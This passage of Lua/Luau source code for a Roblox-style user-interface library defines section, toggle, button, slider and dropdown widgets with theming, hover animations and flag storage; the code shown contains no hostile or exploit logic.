                    TextXAlignment = Enum.TextXAlignment.Center,
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 10, 0, -3),
                    Size = UDim2New(0, 0, 0, 14),
                    AutomaticSize = Enum.AutomaticSize.X,
                    BorderSizePixel = 0,
                    TextSize = 12,
                    BackgroundTransparency = 1,
                    BackgroundColor3 = Library.Theme["Background"],
                    Theme = {TextColor3 = "Text"}
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Text"].Instance,
                    Name = "\0",
                    PaddingRight = UDimNew(0, 4),
                    PaddingLeft = UDimNew(0, 4)
                })

                Library:Embolden(Items["Text"].Instance)

                Items["Elements"] = Instances:Create("ScrollingFrame", {
                    Parent = Items["Background"].Instance,
                    Name = "\0",
                    Active = true,
                    AutomaticCanvasSize = Enum.AutomaticSize.Y,
                    ZIndex = 1,
                    BorderSizePixel = 0,
                    CanvasSize = UDim2New(0, 0, 0, 0),
                    ScrollBarImageColor3 = Data.NoAccentScroll and FromRGB(0, 0, 0) or Library.Theme["Accent"],
                    Theme = (not Data.NoAccentScroll) and {ScrollBarImageColor3 = "Accent"} or nil,
                    MidImage = "rbxassetid://81680855285439",
                    BorderColor3 = FromRGB(0, 0, 0),
                    ScrollBarThickness = 2,
                    Size = UDim2New(1, -2, 1, -(Library.SectionHeader + 2)),
                    Position = UDim2New(0, 0, 0, Library.SectionHeader),
                    TopImage = "rbxassetid://81680855285439",
                    BottomImage = "rbxassetid://81680855285439",
                    BackgroundTransparency = 1,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["ElementsHolder"] = Instances:Create("Frame", {
                    Parent = Items["Elements"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    SelectionGroup = true,
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 14, 0, 3),
                    Size = UDim2New(1, -26, 0, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.Y,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["ElementsHolder"].Instance,
                    Name = "\0",
                    Padding = UDimNew(0, 14),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Instances:Create("UIPadding", {
                    Parent = Items["Elements"].Instance,
                    Name = "\0",
                    PaddingBottom = UDimNew(0, 12)
                })

                Section.Items = Items
            end

            return setmetatable(Section, Library.Sections)
        end

        local FitText = function(TextItem, Parent, Left, Reserve)
            local Text = TextItem.Instance

            Text.TextTruncate = Enum.TextTruncate.AtEnd

            local Update = function()
                if Parent.AbsoluteSize.X <= 0 then
                    return
                end

                if Text.AutomaticSize ~= Enum.AutomaticSize.None then
                    Text.AutomaticSize = Enum.AutomaticSize.None
                end

                local Free = Parent.AbsoluteSize.X - Left - Reserve()
                Text.Size = UDim2New(0, math.max(MathFloor(Free), 0), Text.Size.Y.Scale, Text.Size.Y.Scale == 1 and 0 or 13)
            end

            Library:Connect(Parent:GetPropertyChangedSignal("AbsoluteSize"), function()
                if os.clock() - Library.LastInteract < 0.2 then
                    Library.Deferred[Update] = true
                    return
                end

                Update()
            end)
            Update()

            return Update
        end

        Library.Sections.Toggle = function(self, Data)
            Data = Data or { }

            local Toggle = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Data.Name or Data.name or "Toggle",
                Flag = Data.Flag or Data.flag or Library:NextFlag(),
                Default = Data.Default or Data.default or false,
                Callback = Data.Callback or Data.callback or function() end,

                Value = false
            }

            local Items = { } do
                Items["Toggle"] = Instances:Create("TextButton", {
                    Parent = Toggle.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    Active = false,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    BackgroundTransparency = 1,
                    Size = UDim2New(1, 0, 0, 13),
                    Selectable = false,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Indicator"] = Instances:Create("Frame", {
                    Parent = Items["Toggle"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 0, 0.5, 0),
                    Size = UDim2New(0, 9, 0, 9),
                    BorderSizePixel = 2,
                    BackgroundColor3 = Library.Theme["Element 2"]
                })  Items["Indicator"]:AddToTheme({BackgroundColor3 = function()
                    return Library.Theme["Element 2"]
                end})

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Toggle"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Toggle.Name,
                    Size = UDim2New(0, 0, 0, 13),
                    AnchorPoint = Vector2New(0, 0),
                    Position = UDim2New(0, 17, 0, Library.ToggleTextOffset or 0),
                    TextYAlignment = Enum.TextYAlignment.Top,
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["EXAMPLAR_"] = Instances:Create("Frame", {
                    Parent = Items["Toggle"].Instance,
                    Name = "\0",
                    Position = UDim2New(1, -8, 0, 0),
                    Size = UDim2New(0, 0, 0, 13),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["EXAMPLAR_"].Instance,
                    Name = "\0",
                    FillDirection = Enum.FillDirection.Horizontal,
                    HorizontalAlignment = Enum.HorizontalAlignment.Right,
                    VerticalAlignment = Enum.VerticalAlignment.Center,
                    Padding = UDimNew(0, 5),
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Items["Toggle"]:OnHover(function()
                    if Toggle.Value then return end
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)

                Items["Toggle"]:OnHoverLeave(function()
                    if Toggle.Value then return end
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element 2"]})
                end)
            end

            do
                Library:PinToggleText(Items["Text"].Instance)

                local Accessories = Items["EXAMPLAR_"].Instance:FindFirstChildOfClass("UIListLayout")
                local Update = FitText(Items["Text"], Items["Toggle"].Instance, 17, function()
                    return Accessories.AbsoluteContentSize.X + 14
                end)

                Library:Connect(Accessories:GetPropertyChangedSignal("AbsoluteContentSize"), Update)
            end

            function Toggle:Get()
                return Toggle.Value
            end

            function Toggle:Set(Value)
                Toggle.Value = Value
                Library.Flags[Toggle.Flag] = Value

                if Library.DimDisabledText then
                    Items["Text"]:ChangeItemTheme({TextColor3 = Toggle.Value and "Text" or "Inactive Text"})
                    Items["Text"]:Tween(nil, {TextColor3 = Toggle.Value and Library.Theme["Text"] or Library.Theme["Inactive Text"]})
                end

                if Toggle.Value then
                    Items["Indicator"]:ChangeItemTheme({BackgroundColor3 = "Accent"})
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme.Accent})
                else
                    Items["Indicator"]:ChangeItemTheme({BackgroundColor3 = function()
                        return Library.Theme["Element 2"]
                    end})
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element 2"]})
                end

                if Toggle.Callback then
                    Library:SafeCall(Toggle.Callback, Toggle.Value)
                end

                if Toggle.OnChanged then
                    Toggle.OnChanged()
                end
            end

            function Toggle:SetVisibility(Bool)
                Items["Toggle"].Instance.Visible = Bool
            end

            function Toggle:Colorpicker(Data)
                Data = Data or { }

                local Colorpicker = {
                    Window = Toggle.Window,
                    Page = Toggle.Page,
                    Section = Toggle.Section,

                    Flag = Data.Flag or Data.flag or Library:NextFlag(),
                    Default = Data.Default or Data.default or Color3.fromRGB(255, 255, 255),
                    Alpha = Data.Alpha or Data.alpha or 0,
                    Callback = Data.Callback or Data.callback or function() end
                }

                local NewColorpicker, ColorpickerItems = Library:CreateColorpicker({
                    Parent = Items["EXAMPLAR_"],
                    Page = Colorpicker.Page,
                    Flag = Colorpicker.Flag,
                    Section = Colorpicker.Section,
                    Default = Colorpicker.Default,
                    Alpha = Colorpicker.Alpha,
                    Callback = Colorpicker.Callback,
                })

                return NewColorpicker
            end

            function Toggle:Keybind(Data)
                Data = Data or { }

                local Keybind = {
                    Window = Toggle.Window,
                    Page = Toggle.Page,
                    Section = Toggle.Section,

                    Name = Data.Name or Data.name or Toggle.Name,
                    Flag = Data.Flag or Data.flag or Library:NextFlag(),
                    Default = Data.Default or Data.default or Enum.KeyCode.RightShift,
                    Callback = Data.Callback or Data.callback or function() end,
                    Mode = Data.Mode or Data.mode or "Toggle",
                }

                local NewKeybind = Library:CreateKeybind({
                    Name = Keybind.Name,
                    Parent = Items["EXAMPLAR_"],
                    Flag = Keybind.Flag,
                    Default = Keybind.Default,
                    Mode = Keybind.Mode,
                    Section = Keybind.Section,
                    Callback = Keybind.Callback
                })

                return NewKeybind
            end

            Items["Toggle"]:Connect("MouseButton1Down", function()
                Toggle:Set(not Toggle.Value)
            end)

            Toggle:Set(Toggle.Default)

            Library.SetFlags[Toggle.Flag] = function(Value)
                Toggle:Set(Value)
            end

            return Toggle
        end

        Library.Sections.Button = function(self, Data)
            Data = Data or { }

            local Button = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                UIFont = Data.UIFont ~= false,
                Name = Data.Name or Data.name or "Button",
                Callback = Data.Callback or Data.callback or function() end
            }

            local Items = { } do
                Items["ButtonHolder"] = Instances:Create("Frame", {
                    Parent = Button.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 21),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Outline"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Border"},
                    Parent = Items["ButtonHolder"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 17, 0, 0),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -25, 0, 21),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Border"]
                })

                Items["Inline"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Outline"},
                    Parent = Items["Outline"].Instance,
                    Name = "\0",
                    Position = UDim2New(0, 1, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -2, 1, -2),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Outline"]
                })

                Items["Indicator"] = Instances:Create("TextButton", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Items["Inline"].Instance,
                    Text = "",
                    AutoButtonColor = false,
                    Name = "\0",
                    Position = UDim2New(0, 1, 0, 1),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -2, 1, -2),
                    BorderSizePixel = 0,
                    BackgroundColor3 = Library.Theme["Element"]
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Value"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    FontFace = Button.UIFont and Library.MenuFont or Library.SectionTitleFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Button.Name,
                    AnchorPoint = Vector2New(0, 0.5),
                    Size = UDim2New(1, 0, 1, 0),
                    BackgroundTransparency = 1,
                    Position = UDim2New(0, 6, 0.4166666567325592, 0),
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                do
                    local ValueLabel = Items["Value"].Instance
                    Library.TextShiftObjects[ValueLabel] = nil
                    ValueLabel.AutomaticSize = Enum.AutomaticSize.None
                    ValueLabel.AnchorPoint = Vector2New(0, 0)
                    ValueLabel.Position = UDim2New(0, 0, 0, 0)
                    ValueLabel.Size = UDim2New(1, 0, 1, 0)
                    if Button.UIFont then
                        Library:PixelCenter(ValueLabel, 0)
                    else
                        Library:PixelCenter(ValueLabel, 0)
                        Library:Embolden(ValueLabel)
                    end
                end

                Items["ButtonHolder"]:OnHover(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)

                Items["ButtonHolder"]:OnHoverLeave(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element"]})
                end)
            end

            function Button:Press()
                Items["Value"]:Tween(nil, {TextColor3 = Library.Theme.Accent})
                Library:SafeCall(Button.Callback)
                task.wait(0.1)
                Items["Value"]:Tween(nil, {TextColor3 = Library.Theme["Text"]})
            end

            function Button:SetVisibility(Bool)
                Items["ButtonHolder"].Instance.Visible = Bool
            end

            Items["Indicator"]:Connect("MouseButton1Down", function()
                Button:Press()
            end)

            return Button
        end

        Library.Sections.Slider = function(self, Data)
            Data = Data or { }

            local Slider = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Data.Name or Data.name or "Slider",
                Flag = Data.Flag or Data.flag or Library:NextFlag(),
                Min = Data.Min or Data.min or 0,
                Decimals = Data.Decimals or Data.decimals or 1,
                Suffix = Data.Suffix or Data.suffix or "",
                Max = Data.Max or Data.max or 100,
                Default = Data.Default or Data.Default or 0,
                Callback = Data.Callback or Data.callback or function() end,

                Value = 0,
                Sliding = false
            }

            local Items = { } do
                Items["Slider"] = Instances:Create("Frame", {
                    Parent = Slider.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 27),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Indicator"] = Instances:Create("TextButton", {
                    Theme = {BackgroundColor3 = "Element 2"},
                    Parent = Items["Slider"].Instance,
                    Text = "",
                    AutoButtonColor = false,
                    Name = "\0",
                    Position = UDim2New(0, 17, 0, 17),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -25, 0, 9),
                    BorderSizePixel = 2,
                    BackgroundColor3 = Library.Theme["Element 2"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Accent"] = Instances:Create("Frame", {
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(0.5, -2, 1, 0),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(166, 147, 243)
                })  Items["Accent"]:AddToTheme({BackgroundColor3 = "Accent"})

                Instances:Create("UIGradient", {
                    Parent = Items["Accent"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Slider"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Slider.Name,
                    Size = UDim2New(0, 0, 0, 13),
                    Position = UDim2New(0, 17, 0, -2),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Value"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Text"},
                    Parent = Items["Slider"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "",
                    AnchorPoint = Vector2New(1, 0),
                    Size = UDim2New(0, 0, 0, 13),
                    Position = UDim2New(1, -12, 0, -2),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Indicator"]:OnHover(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)

                Items["Indicator"]:OnHoverLeave(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element 2"]})
                end)
            end

            do
                local ValueLabel = Items["Value"].Instance
                local Update = FitText(Items["Text"], Items["Slider"].Instance, 17, function()
                    return ValueLabel.AbsoluteSize.X + 18
                end)

                Library:Connect(ValueLabel:GetPropertyChangedSignal("AbsoluteSize"), Update)
            end

            function Slider:Get()
                return Slider.Value
            end

            function Slider:Set(Value)
                Slider.Value = Library:Round(MathClamp(Value, Slider.Min, Slider.Max), Slider.Decimals)
                Library.Flags[Slider.Flag] = Slider.Value

                Items["Accent"]:Tween(TweenInfo.new(0.1, Enum.EasingStyle.Quart, Enum.EasingDirection.Out), {Size = UDim2New((Slider.Value - Slider.Min) / (Slider.Max - Slider.Min), 0, 1, 0)})
                Items["Value"].Instance.Text = StringFormat("%s%s", Slider.Value, Slider.Suffix)

                if Slider.Callback then
                    Library:SafeCall(Slider.Callback, Slider.Value)
                end
            end

            function Slider:SetVisibility(Bool)
                Items["Slider"].Instance.Visible = Bool
            end

            Items["Indicator"]:Connect("InputBegan", function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    Slider.Sliding = true

                    local SizeX = (Input.Position.X - Items["Indicator"].Instance.AbsolutePosition.X) / Items["Indicator"].Instance.AbsoluteSize.X
                    local Value = ((Slider.Max - Slider.Min) * SizeX) + Slider.Min

                    Slider:Set(Value)
                end
            end)

            Items["Indicator"]:Connect("InputEnded", function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseButton1 then
                    Slider.Sliding = false
                end
            end)

            Library:Connect(UserInputService.InputChanged, function(Input)
                if Input.UserInputType == Enum.UserInputType.MouseMovement then
                    if Slider.Sliding then
                        local SizeX = (Input.Position.X - Items["Indicator"].Instance.AbsolutePosition.X) / Items["Indicator"].Instance.AbsoluteSize.X
                        local Value = ((Slider.Max - Slider.Min) * SizeX) + Slider.Min

                        Slider:Set(Value)
                    end
                end
            end)

            if Slider.Default then
                Slider:Set(Slider.Default)
            end

            Library.SetFlags[Slider.Flag] = function(Value)
                Slider:Set(Value)
            end

            return Slider
        end

        Library.Sections.Dropdown = function(self, Data)
            Data = Data or { }

            local Dropdown = {
                Window = self.Window,
                Page = self.Page,
                Section = self,

                Name = Data.Name or Data.name or "Dropdown",
                Flag = Data.Flag or Data.flag or Library:NextFlag(),
                Default = Data.Default or Data.default or "",
                Multi = Data.Multi or Data.multi or false,
                Items = Data.Items or Data.items or { },
                Callback = Data.Callback or Data.callback or function() end,

                Options = { },
                Value = { },
                IsOpen = false
            }

            local Items = { } do
                Items["Dropdown"] = Instances:Create("Frame", {
                    Parent = Dropdown.Section.Items["ElementsHolder"].Instance,
                    Name = "\0",
                    BackgroundTransparency = 1,
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, 0, 0, 38),
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Indicator"] = Instances:Create("TextButton", {
                    Theme = {BackgroundColor3 = "Element"},
                    Parent = Items["Dropdown"].Instance,
                    Text = "",
                    AutoButtonColor = false,
                    Name = "\0",
                    Position = UDim2New(0, 17, 0, 17),
                    BorderColor3 = FromRGB(0, 0, 0),
                    Size = UDim2New(1, -25, 0, 21),
                    BorderSizePixel = 2,
                    BackgroundColor3 = Library.Theme["Element"],
                    ClipsDescendants = true,
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIGradient", {
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    Rotation = 90,
                    Color = RGBSequence{RGBSequenceKeypoint(0, FromRGB(255, 255, 255)), RGBSequenceKeypoint(1, FromRGB(163, 163, 163))}
                })

                Items["Icon"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Inactive Text"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Library.DropdownIcon[1],
                    TextSize = 14,
                    AnchorPoint = Vector2New(1, 0.5),
                    Position = UDim2New(1, -4, 0.5, 0),
                    Size = UDim2New(0, 12, 0, 14),
                    BackgroundTransparency = 1,
                    BorderSizePixel = 0,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Value"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = "Inactive Text"},
                    Parent = Items["Indicator"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme["Inactive Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = "--",
                    Size = UDim2New(0.018518518656492233, 0, 0.8333333134651184, 0),
                    AnchorPoint = Vector2New(0, 0.5),
                    Position = UDim2New(0, 6, 0.4166666567325592, 0),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.XY,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["Text"] = Instances:Create("TextLabel", {
                    Theme = {TextColor3 = Data.TextTheme or "Text"},
                    Parent = Items["Dropdown"].Instance,
                    Name = "\0",
                    FontFace = Library.MenuFont,
                    TextColor3 = Library.Theme[Data.TextTheme or "Text"],
                    BorderColor3 = FromRGB(0, 0, 0),
                    Text = Dropdown.Name,
                    Size = UDim2New(0, 0, 0, 13),
                    Position = UDim2New(0, 17, 0, -2),
                    BackgroundTransparency = 1,
                    TextXAlignment = Enum.TextXAlignment.Left,
                    BorderSizePixel = 0,
                    AutomaticSize = Enum.AutomaticSize.X,
                    TextSize = 12,
                    BackgroundColor3 = FromRGB(255, 255, 255)
                })

                Items["DropdownHolder"] = Instances:Create("Frame", {
                    Theme = {BackgroundColor3 = "Background"},
                    Parent = Library.UnusedHolder.Instance,
                    Name = "\0",
                    Size = UDim2New(0, 216, 0, 25),
                    Position = UDim2New(0, 253, 0, 84),
                    BorderColor3 = FromRGB(0, 0, 0),
                    BorderSizePixel = 2,
                    Visible = false,
                    AutomaticSize = Enum.AutomaticSize.Y,
                    BackgroundColor3 = Library.Theme["Background"]
                })

                Instances:Create("UIStroke", {
                    Theme = {Color = "Outline"},
                    Parent = Items["DropdownHolder"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Outline"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                })
                Instances:Create("UIStroke", {
                    Theme = {Color = "Border"},
                    Parent = Items["DropdownHolder"].Instance,
                    Name = "\0",
                    Color = Library.Theme["Border"],
                    LineJoinMode = Enum.LineJoinMode.Miter,
                    ApplyStrokeMode = Enum.ApplyStrokeMode.Border,
                    BorderOffset = UDimNew(0, 1)
                })

                Instances:Create("UIListLayout", {
                    Parent = Items["DropdownHolder"].Instance,
                    Name = "\0",
                    SortOrder = Enum.SortOrder.LayoutOrder
                })

                Items["Indicator"]:OnHover(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Hovered Element"]})
                end)

                Items["Indicator"]:OnHoverLeave(function()
                    Items["Indicator"]:Tween(nil, {BackgroundColor3 = Library.Theme["Element"]})
                end)
            end

            local Debounce = false
            local RenderStepped

            do
                FitText(Items["Text"], Items["Dropdown"].Instance, 17, function()
                    return 8
                end)

                local ValueLabel = Items["Value"].Instance
                local Box = Items["Indicator"].Instance

                ValueLabel.AutomaticSize = Enum.AutomaticSize.None
                ValueLabel.TextTruncate = Enum.TextTruncate.AtEnd

                local UpdateValue = function()
                    ValueLabel.Size = UDim2New(0, math.max(Box.AbsoluteSize.X - 28, 0), 0.8333, 0)
                end

                Library:Connect(Box:GetPropertyChangedSignal("AbsoluteSize"), UpdateValue)
                UpdateValue()
            end

            function Dropdown:SetOpen(Bool)
                if Debounce then
                    return
                end

                Dropdown.IsOpen = Bool

                Items["Icon"].Instance.Text = Bool and Library.DropdownIcon[2] or Library.DropdownIcon[1]
                Items["Icon"]:Tween(nil, {TextColor3 = Bool and Library.Theme["Accent"] or Library.Theme["Inactive Text"]})

                Debounce = true

                if Dropdown.IsOpen then
                    Items["DropdownHolder"].Instance.Visible = true
                    Items["DropdownHolder"].Instance.Parent = Library.Holder.Instance
                    Library:RaiseZ(Items["DropdownHolder"], 300)

                    RenderStepped = RunService.RenderStepped:Connect(function()
                        Items["DropdownHolder"].Instance.Position = UDim2New(
                            0,
                            Items["Indicator"].Instance.AbsolutePosition.X,
                            0,
                            Items["Indicator"].Instance.AbsolutePosition.Y + Items["Indicator"].Instance.AbsoluteSize.Y * 3 + 19
                        )
                        Items["DropdownHolder"].Instance.Size = UDim2New(0, Items["Indicator"].Instance.AbsoluteSize.X, 0, 0)
                    end)

                    for Index, Value in Library.OpenFrames do
                        Value:SetOpen(false)
                    end

                    Library.OpenFrames[Dropdown] = Dropdown
                else
                    if Library.OpenFrames[Dropdown] then
                        Library.OpenFrames[Dropdown] = nil
                    end

                    if RenderStepped then
                        RenderStepped:Disconnect()
                        RenderStepped = nil
                    end
                end

                local Descendants = Items["DropdownHolder"].Instance:GetDescendants()
                TableInsert(Descendants, Items["DropdownHolder"].Instance)

                local NewTween

                for Index, Value in Descendants do
                    local TransparencyProperty = Tween:GetProperty(Value)

                    if not TransparencyProperty then
                        continue
                    end

                    if type(TransparencyProperty) == "table" then
                        for _, Property in TransparencyProperty do
                            NewTween = Tween:FadeItem(Value, Property, Bool, Library.FadeSpeed)
                        end
                    else
                        NewTween = Tween:FadeItem(Value, TransparencyProperty, Bool, Library.FadeSpeed)
                    end
                end

                NewTween.Tween.Completed:Connect(function()
                    Debounce = false
                    Items["DropdownHolder"].Instance.Visible = Dropdown.IsOpen
                    task.wait(0.2)
                    Items["DropdownHolder"].Instance.Parent = not Dropdown.IsOpen and Library.UnusedHolder.Instance or Library.Holder.Instance
                end)
            end

            function Dropdown:SetVisibility(Bool)
                Items["Dropdown"].Instance.Visible = Bool
            end

            function Dropdown:Add(Option)
                local OptionItems = { } do
                    OptionItems["Disabled"] = Instances:Create("TextButton", {
                        Parent = Items["DropdownHolder"].Instance,
                        Name = "\0",
                        Text = "",
                        AutoButtonColor = false,
                        FontFace = Library.MenuFont,
                        TextColor3 = FromRGB(0, 0, 0),
                        TextTransparency = 1,
                        Size = UDim2New(1, 0, 0, 25),
                        Selectable = true,
                        BackgroundTransparency = 1,
                        BorderSizePixel = 0,
                        BorderColor3 = FromRGB(0, 0, 0),
                        Active = true,
                        TextSize = 12,
                        BackgroundColor3 = FromRGB(255, 255, 255)
                    })

                    OptionItems["Accent1"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BackgroundTransparency = 1,
                        Size = UDim2New(0, 1, 0, 0),
                        BorderColor3 = FromRGB(0, 0, 0),
                        AnchorPoint = Vector2New(0, 0.5),
                        Position = UDim2New(0, 0, 0.5, 0),
                        ZIndex = 2,
                        BorderSizePixel = 0,
                        BackgroundColor3 = FromRGB(166, 147, 243)
                    })  OptionItems["Accent1"]:AddToTheme({BackgroundColor3 = "Accent"})

                    OptionItems["Accent2"] = Instances:Create("Frame", {
                        Parent = OptionItems["Disabled"].Instance,
                        Name = "\0",
                        BorderColor3 = FromRGB(0, 0, 0),
                        BackgroundTransparency = 1,
                        Position = UDim2New(0, 1, 0.5, 0),
                        AnchorPoint = Vector2New(0, 0.5),
                        ZIndex = 2,
